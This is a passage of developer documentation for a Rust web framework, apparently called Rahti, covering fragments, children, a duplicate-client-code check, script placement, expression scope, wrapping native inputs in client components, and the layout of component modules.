The siblings land in the markup of the template that places them, as
written, with nothing around them: a `<dl>` holds the `<dt>` and `<dd>`
directly, and rows a fragment writes are their `<tbody>`'s own.

Rules:

- a fragment is a *root*: of a server component's `html!`, or of the
  children between a component's tags. Inside an element siblings need no
  wrapper, and the form is refused (`RAHTI_FRAGMENT`);
- a route file's template and a client component are one element each
  (`RAHTI_ONE_ROOT`): the runtime mounts a route file whole, and renders a
  client component as its tag;
- a root layout writes `<html>` literally: a fragment is not a document.

## Children

Children are not implicit in the function: declare `children: Html`, then
write `{pp.props.children}` where they render. It is the only form that places
them, in a server component and a client component alike; in a client
component `html!` writes it as the `<slot>` the browser places them at, and
an authored `<slot>` is refused (`RAHTI_SLOT`). At the call site they are
what sits between the tags: markup, text, other component tags, Rust
values, or several siblings, joined in order:

```rust
<Card title="Profile">
    <p>"Ada"</p>
    <Badge text="Rust" />
</Card>
```

An empty tag pair, `<Card title="…"></Card>`, passes `Html::empty()`. A
self-closing tag passes no `children` argument at all: it is the form for a
component that declares none, and a component that does declare one receives
`Html::empty()`.

Children are written by the file that writes them and read its scope, the
way React children close over the component that rendered them. A page's
`<Card><b>{count}</b></Card>` keeps `{count}` the page's, updated when the
page's state changes, whatever `Card` is and however many components the
children are handed through. That holds when the receiving component places
`{pp.props.children}` inside its own `pp-for` (the children render once per row) and
when the tag sits in a page's `pp-for`, with the children reading the loop
variable. Siblings written between the tags, with or without a `<>…</>`
around them, read the writer too.

Children never carry a `<script>` of their own (`RAHTI_SCRIPT_PLACE`): they
read the writer's. Markup that needs a scope of its own is a client
component, placed among them as a tag.

Children built in Rust are bound in a `let` and placed by name, or passed
positionally through the call form; they are markup in the writer's template
like any other:

```rust
let rows = Html::concat(items.iter().map(|item| html! {
    <li>{pp.props.item}</li>
}));
```

```rust
<Card title="Rows">
    <ul>{pp.props.rows}</ul>
</Card>
```

A component that takes `children` and passes them on writes `{pp.props.children}`
between the next component's tags, alone or beside markup of its own.

## Write It Once

Markup, bindings and script functions are written once; a copy is a
duplicate to remove, not a second implementation to keep in step. When the
same element with the same handlers, or the same script function, is about
to appear in a second place, stop and give it one home:

| What is about to be copied | Where it goes |
| --- | --- |
| An element with its handlers, the state they change, the functions they call | a client `#[component]`; see "Wrapping a Native Input" |
| A function that renders nothing: a formatter, a slice of a list, a date helper | a module under `public/js/`; see "Shared Client Helpers" in `pulsepoint.md` |
| Markup with no client code | a server `#[component]` with typed props |

`cargo rahti check` compares the functions every template script declares
and fails on one written in more than one script, as
`RAHTI_DUPLICATE_CLIENT_CODE`, naming every copy with its `file:line`. Two
functions are the same when their parameters and bodies match once comments
and spacing are set aside; a different name does not make a copy a different
function. A body of 32 characters or more counts the second time it is
written; a shorter body of two statements or more counts the third time. A
one-statement function every page has its own reason to write, such as
`function close() { setOpen(false); }`, is never reported.

A function that only passes values on is wiring, not a copy, and its length
never makes it a duplicate; with two statements it counts the third time, as
any short body does. Two components arrive at the same wiring between their
own state and their own functions without either copying the other. A body
is wiring when every statement is one call that meets both of these:

- **The function called is a bare name**: `setSelected(…)`, `announce(…)`,
  also after `return` or `await`. A dotted call is not:
  `window.format.money(…)`, `input.current.focus()`,
  `event.preventDefault()`.
- **Every argument is a name, a dotted path, a number or a plain string**:
  `select(id, row.id, 2, "row")`. Anything computed is not: a call inside
  the call (`setSorts(next(sorts))`), an operator (`setCount(count + 1)`), an
  object, an array, an arrow function, a template literal.

```javascript
const commit = (next) => { setSelected(next); announce(next); };  // wiring
const close = () => setOpen(false);                               // wiring
const bump = () => { setCount(count + 1); };                      // computes: compared
const sortBy = (key) => { setSorts(window.tables.next(sorts, key)); };  // computes: compared
```

The last line is the one to read twice. Moving a function into
`window.tables` and then writing the same one-line wrapper around it in two
scripts leaves a copy: the wrapper holds the state's name, the helper's name
and how the two are joined, and that is what both scripts repeat. Do not
rename a parameter, reorder statements or split the wrapper to get past the
check; give the repeated thing its one home:

- **The two blocks are the same control** (the same header that sorts, the
  same toolbar): the element, its handler, the state and the wrapper move
  into one `#[component]`, and each page passes its data as props.
- **The two blocks are different** and only the call is alike: drop the
  wrapper and write the call where it is used,
  `onclick={setSorts(window.tables.next(sorts, "name"))}`. A handler or a
  binding in markup is not compared as a function.

Markup is compared the same way. An element is a block once it holds a
handler and three client `{…}` expressions in all, its own and those of the
elements inside it; an input with its `value`, its `oninput` and the button
that submits it is one. A block written the same in two places, whatever
its spacing, is reported at its outermost element: `` the `<div>` block and
its 2 handlers are written the same in 2 places ``. A lone button with one
handler is not a block, markup with no handler is not compared, and a
component tag used in two places is never a copy.

`cargo rahti generate component <Name>` starts a component that already
passes the check; `--field` starts one that wraps a native input.

## One Script, Inside Its Block

A file has one scope, so it carries one `<script>`, a bare one compiled into
the client registry, inside its root. The files that have one are a route
file (`page.rs`, `layout.rs`, `error.rs`, `not-found.rs`) and a client
component. A `<script type="application/json">` data block is not a
component script and is not counted; a `<script type="module" src="…">` is
written only in the root layout's `<head>`, which is served as written.
`html!` refuses the shapes where a script would have no scope or the wrong
one:

- **A second script in one block**: `RAHTI_SECOND_SCRIPT`. Merge the two,
  or give the second, with the markup it serves, a `#[component]` of its own.
- **A script among a component's children, or in a loop's rows**:
  `RAHTI_SCRIPT_PLACE`. Children read the script of the file that writes
  them, so the script goes inside the file's root:

```rust
// Refused: the `<script>` sits between AppShell's tags.
html! {
    <AppShell active="inbox">
        <div class="flex flex-col">…</div>
        <script>r##"const [rows, setRows] = pp.state([]);"##</script>
    </AppShell>
}

// The page's root is the `<main>`, and its script is inside it.
html! {
    <main>
        <AppShell active="inbox">
            <div class="flex flex-col">…</div>
        </AppShell>
        <script>r##"const [rows, setRows] = pp.state([]);"##</script>
    </main>
}
```

- **A script in markup that has no file of its own**, a server component or
  a helper's `html!`: `RAHTI_SCRIPT_IN_SERVER_MARKUP`.

## Which Scope Evaluates an Expression

A client `{…}` is evaluated in one scope: the names a script declares at its
top level, with that file's loop rows, and, in a client component, its
`pp.props`. Where the expression is written decides which.

| Where the `{…}` is written | Scope that evaluates it |
| --- | --- |
| A route file's template, its own markup | the route file's script |
| A server component's markup, or `Html` built in a `let` or a function | the template it lands in: the route file or client component that places it |
| A client component's markup, its root included | the component's script and `pp.props` |
| A `{…}` prop or callback on a client component's tag | the writer's, and the component is handed the result as a prop |
| Children written between a component's tags | the writer's |

An expression is evaluated by the file that wrote it, as in React: what a
writer puts on a component's tag is evaluated in the writer's scope, and the
component is handed the result. A component never receives its writer's
names, and a writer never reads a component's. A name the evaluating scope
does not declare is refused at build time (`RAHTI_UNKNOWN_NAME`); see "Names
a Block Can Read" in `pulsepoint.md`.

## Wrapping a Native Input

When the same input, label and handlers are about to be written a second
time, they become one client `#[component]`. The component keeps the native
`<input>`, adds a label and behaviour of its own, and the caller drives it
with props:

```rust
use crate::rahti::client::{Callback, Prop};
use crate::rahti::{Html, component, html};

#[component]
pub fn DateField(
    label: &str,
    name: &str,
    value: Option<Prop<String>>,
    max: Option<Prop<String>>,
    on_change: Callback<String>,
) -> Html {
    html! {
        <label class="field">
            {pp.props.label}
            <input
                type="date"
                name={pp.props.name}
                value={pp.props.value ?? ""}
                max={pp.props.max ?? ""}
                onchange={changed(event)}
                onfocus={setTouched(true)}
            />
            <small hidden={!touched}>"Pick a day"</small>
            <script>r##"
                const [touched, setTouched] = pp.state(false);

                /** @param {Event} event */
                function changed(event) {
                    const input = /** @type {HTMLInputElement} */ (event.currentTarget);
                    pp.props.onChange(input.value);
                }
            "##</script>
        </label>
    }
}
```

```rust
html! {
    <form>
        <DateField label="From" name="from" value={from} max={to} on_change={setFrom} />
        <DateField label="To" name="to" value={to} on_change={setTo} />
        <script>r##"
            const [from, setFrom] = pp.state("");
            const [to, setTo] = pp.state("");
        "##</script>
    </form>
}
```

How each part travels:

- **Text the server knows** (`label`, `name`) is a Rust parameter, read as
  `{pp.props.label}` in the markup and passed as a literal or
  `{pp.props.name}` on the tag.
- **A value from the caller's state** (`value={from}`, `max={to}`) is a
  `Prop<String>` parameter, evaluated in the caller's scope and read as
  `pp.props.value`. The inner `<input value={pp.props.value ?? ""}>` follows
  the caller's state on every render. It is an `Option`, so the second tag
  leaves `max` out.
- **A change going back** is a callback: the parameter
  `on_change: Callback<String>`, written `on_change={setFrom}` at the tag and
  called as `pp.props.onChange(value)`. Every tag passes it; one a tag may
  leave out is `Option<Callback<String>>`, called as
  `pp.props.onChange?.(value)`. It is given a function, a name or
  `on_close={() => setOpen(false)}`, never a call: `setOpen(false)` there
  runs as the tag renders (`RAHTI_PROP_CALLED`). The script check holds each
  call to the parameter's `T`.
- **The component's own behaviour** (`touched`, `changed`) lives in its
  script and is written on its elements. Each instance has its own state.
- **Every tag is checked**: a misspelled prop is a compile error at the
  tag, a missing `Prop` or `Callback` is `RAHTI_PROP_MISSING`, and a value
  of the wrong type is a script-check error at the tag.

`cargo rahti generate component DateField --field` writes this shape.

### Passing everything to the input

A wrapper that adds nothing to what the caller says about the input writes
each prop on the `<input>` itself, beside state and handlers of its own:

```rust
#[component]
pub fn DateInput(
    name: &str,
    required: Option<Prop<bool>>,
    value: Option<Prop<String>>,
    max: Option<Prop<String>>,
    on_change: Callback<String>,
) -> Html {
    html! {
        <span class="date-input">
            <input
                type="date"
                name={pp.props.name}
                required={pp.props.required ?? false}
                value={pp.props.value}
                max={pp.props.max}
                onchange={pp.props.onChange(event.currentTarget.value)}
                onclick={toggle()}
            />
            <script>r##"
                const open = pp.ref(false);

                function toggle() {
                    open.current = !open.current;
                }
            "##</script>
        </span>
    }
}
```

```rust
<DateInput name="from" value={from} max={today} on_change={setFrom} />
```

`from`, `today` and `setFrom` are the caller's, and the caller's scope
evaluates them; the component is handed the results, the way a React
component is. The input follows the caller's state, and a change calls the
caller's function with the caller's names. A function the component
declares under the same name is never the one called. A component that also
acts on the event writes its own handler and calls the callback from it:

```rust
<input value={pp.props.value} onchange={changed(event)} />
// in the script:
// function changed(event) { setTouched(true); pp.props.onChange(event.currentTarget.value); }
```

A `value` the caller leaves out is `undefined`, and an `<input
value={undefined}>` is not controlled, as in React: it shows what the user
types, and follows the prop again once the caller passes one. Write
`value={pp.props.value ?? ""}` for a field that is always the caller's.

A caller's `pp-ref={…}` on the tag binds the component's root element. To
hand a whole object of attributes, declare it as one prop,
`rest: Prop<BTreeMap<String, crate::rahti::serde_json::Value>>`, pass it
`rest={rest}`, and spread it on the input, `<input {...pp.props.rest} />`.

## Component Modules

Application component files live under `src/components/`. Nested directories
are supported. File and directory names must be valid, non-keyword Rust module
identifiers: do not start with a digit or use hyphens. Dotfiles and non-Rust
files are ignored. `rahti-build` regenerates module files, making a direct file
available as:

```rust
crate::components::<file>::<Component>
```

One file may export several components. A nested file is reached through its
full generated module path.

A component nothing renders is reported by `cargo check` as
`function … is never used`. Delete it, or mark one that is deliberately ahead
of its caller with `#[expect(dead_code, reason = "…")]`; see "Dead Code" in
`configuration-and-tooling.md`.

Components live in `src/components/`. That is the only directory the build
generates module files for. The scaffold's `globals.css` points Tailwind at
all of `src/`, so the classes of any Rust file under it are compiled; a
component imported from another crate is styled only when `globals.css`
names that crate's source in an `@source` line of its own.
